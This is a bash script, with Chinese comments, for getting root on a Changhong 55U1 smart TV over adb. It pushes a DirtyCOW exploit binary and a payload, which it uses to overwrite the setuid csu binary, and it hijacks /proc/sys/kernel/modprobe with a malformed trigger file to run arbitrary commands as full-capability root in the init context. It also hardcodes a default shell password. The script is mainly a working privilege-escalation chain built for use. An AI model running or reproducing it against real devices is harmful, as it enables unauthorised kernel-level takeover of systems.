#!/bin/bash
# 走 adb 的长虹 55U1 操作入口（不依赖「简桌面」:8765 服务）。
#   adbroot.sh shell [命令]        以 uid 2000 执行（自动过 mksh 的密码门；命令也可从 stdin 读）
#   adbroot.sh root   [命令]       以 root 执行（uid 0，无能力集；必要时先重打 DirtyCOW）
#   adbroot.sh fullroot [命令]     以满能力 root 执行（命令可给参数，也可从 stdin 读；经 modprobe 回到 init 上下文）
#   adbroot.sh ensure              只把提权链准备好（推二进制 + 打 DirtyCOW），输出 csu 的 id
#   adbroot.sh pm|am|dumpsys|...   以 uid 2000 跑 app_process 类工具（自动过它的两道密码门），如 adbroot.sh pm list packages -3
#   adbroot.sh rootenv '命令'      以 root 执行，并带上 adb shell 的环境变量（pm / am 等 Java 工具以 root 跑要这样）
# 环境变量: SERIAL(默认按 TV_IP / .env / TV_MAC 找到的电视 IP:5555，见 tv-ip.sh)  PW(默认 smart_ch)
set -euo pipefail
# shellcheck source=_common.sh
source "$(cd "$(dirname "$0")" && pwd)/_common.sh"

usage() { sed -n '2,9p' "$0" | sed 's/^# \{0,1\}//'; }

CMD="${1:-}"
case "$CMD" in
  -h|--help) usage; exit 0 ;;
  "") usage >&2; exit 1 ;;
  shell|pm|am|dumpsys|monkey|cmd|input|uiautomator|settings|root|rootenv|fullroot|ensure) ;;
  *) usage >&2; exit 1 ;;
esac

SERIAL="$(resolve_serial)"
PW="${PW:-smart_ch}"
D=/data/local/tmp
adb() { command adb -s "$SERIAL" "$@"; }

gate() { printf '%s\n' "$PW"; sleep 0.4; }

# adb shell 不会在本地 stdin 结束时给远端发 EOF，必须靠末尾的 exit 退出；进入 sh 后关掉回显与 PS1 保持输出干净
stream() { gate; printf 'stty -echo 2>/dev/null; PS1=\n'; cat; printf '\nexit\n'; sleep 0.3; }

shell2000() {
  if [ $# -gt 0 ]; then
    { gate; printf 'stty -echo 2>/dev/null; PS1=\n%s\n' "$*"; printf 'exit\n'; sleep 0.3; } | adb shell sh 2>&1
  else
    stream | adb shell sh 2>&1
  fi
}

csu_shell() { stream | adb shell "/system/xbin/csu" 2>&1; }

pwn_csu() {
  adb push "$PROJECT_ROOT/exploit/bin/dirtycow" "$D/dirtycow" >/dev/null 2>&1
  adb push "$PROJECT_ROOT/exploit/bin/payload" "$D/payload" >/dev/null 2>&1
  shell2000 "chmod 755 $D/dirtycow $D/payload; $D/dirtycow /system/xbin/csu $D/payload 20" | tail -2
}

root_shell() {
  local u
  u="$(printf 'id\n' | csu_shell || true)"
  case "$u" in *uid=0*) ;; *) pwn_csu >/dev/null ;; esac
  csu_shell
}

# 跑 pm / am / dumpsys / settings 等 app_process 工具（uid 2000）：自动过两道 mksh 密码门，
# 先去 \r 再过滤内部标记和提示行；若未看到 NXEND 标记则返回非零退出码。
javatool() {
  local out
  out="$(mktemp "${TMPDIR:-/tmp}/nx-javatool.XXXXXX")"
  trap 'rm -f "${out:-}"' RETURN
  {
    gate
    printf 'stty -echo 2>/dev/null; PS1=\necho NXBEGIN; %s; echo NXEND\n' "$*"
    for _ in 1 2 3 4 5 6 7 8 9 10 11 12; do
      sleep 1.2
      grep -aq '^NXEND' "$out" && break
      printf '%s\n' "$PW"
    done
    printf 'exit\n'; sleep 0.3
  } | adb shell "${RUNNER:-sh}" 2>&1 | tr -d '\r' | tee "$out" \
    | sed -n '/^NXBEGIN/,/^NXEND/p' \
    | grep -aE -v "^(NXBEGIN|NXEND)$|^Password: *$|Permission denied|^${PW}$" || true
  grep -aq '^NXEND$' "$out"
}

case "$CMD" in
  shell)
    shift
    shell2000 "$@" ;;
  pm|am|dumpsys|monkey|cmd|input|uiautomator|settings)
    javatool "$@" ;;
  root)
    shift
    if [ $# -gt 0 ]; then root_shell <<<"$*"; else root_shell; fi ;;
  rootenv)
    shift
    env_lines="$(shell2000 'busybox tr "\\0" "\\n" < /proc/self/environ' | tr -d '\r' \
      | grep -aE '^(BOOTCLASSPATH|LD_LIBRARY_PATH|ANDROID_DATA|ANDROID_ROOT|EXTERNAL_STORAGE)=[A-Za-z0-9_./:-]+$' || true)"
    case "$env_lines" in
      *BOOTCLASSPATH=*) ;;
      *) die "没取到 adb shell 的环境变量（adb 通吗？）" ;;
    esac
    {
      while IFS= read -r kv; do
        [ -n "$kv" ] && printf 'export "%s"\n' "$kv"
      done <<< "$env_lines"
      if [ $# -gt 0 ]; then printf '%s\n' "$*"; else cat; fi
    } | root_shell ;;
  fullroot)
    shift
    # 经 /proc/sys/kernel/modprobe 以 init 上下文（满能力 root）执行命令；助手脚本入口首行即复位 modprobe
    {
      echo "busybox rm -f /dev/nx-umh.out /dev/nx-trig.bin"
      echo "cat > /dev/nx-umh.cmd <<'__NX_UMH_EOF__'"
      if [ $# -gt 0 ]; then printf '%s\n' "$*"; else cat; fi
      echo "__NX_UMH_EOF__"
      printf '%s\n' "busybox printf '#!/system/bin/sh\\necho /sbin/modprobe > /proc/sys/kernel/modprobe\\nexport PATH=/sbin:/system/sbin:/system/bin:/system/xbin\\n/system/bin/sh /dev/nx-umh.cmd > /dev/nx-umh.out 2>&1\\n' > /dev/nx-umh.sh"
      printf '%s\n' "busybox printf '\\377\\377\\000\\000' > /dev/nx-trig.bin"
      echo "chmod 755 /dev/nx-umh.sh /dev/nx-trig.bin; chmod 644 /dev/nx-umh.cmd"
      echo "echo /dev/nx-umh.sh > /proc/sys/kernel/modprobe"
    } | root_shell >/dev/null
    shell2000 "/dev/nx-trig.bin" >/dev/null 2>&1 || true
    printf 'echo /sbin/modprobe > /proc/sys/kernel/modprobe\ncat /dev/nx-umh.out\n' | root_shell ;;
  ensure)
    pwn_csu
    printf 'id\n' | csu_shell ;;
esac
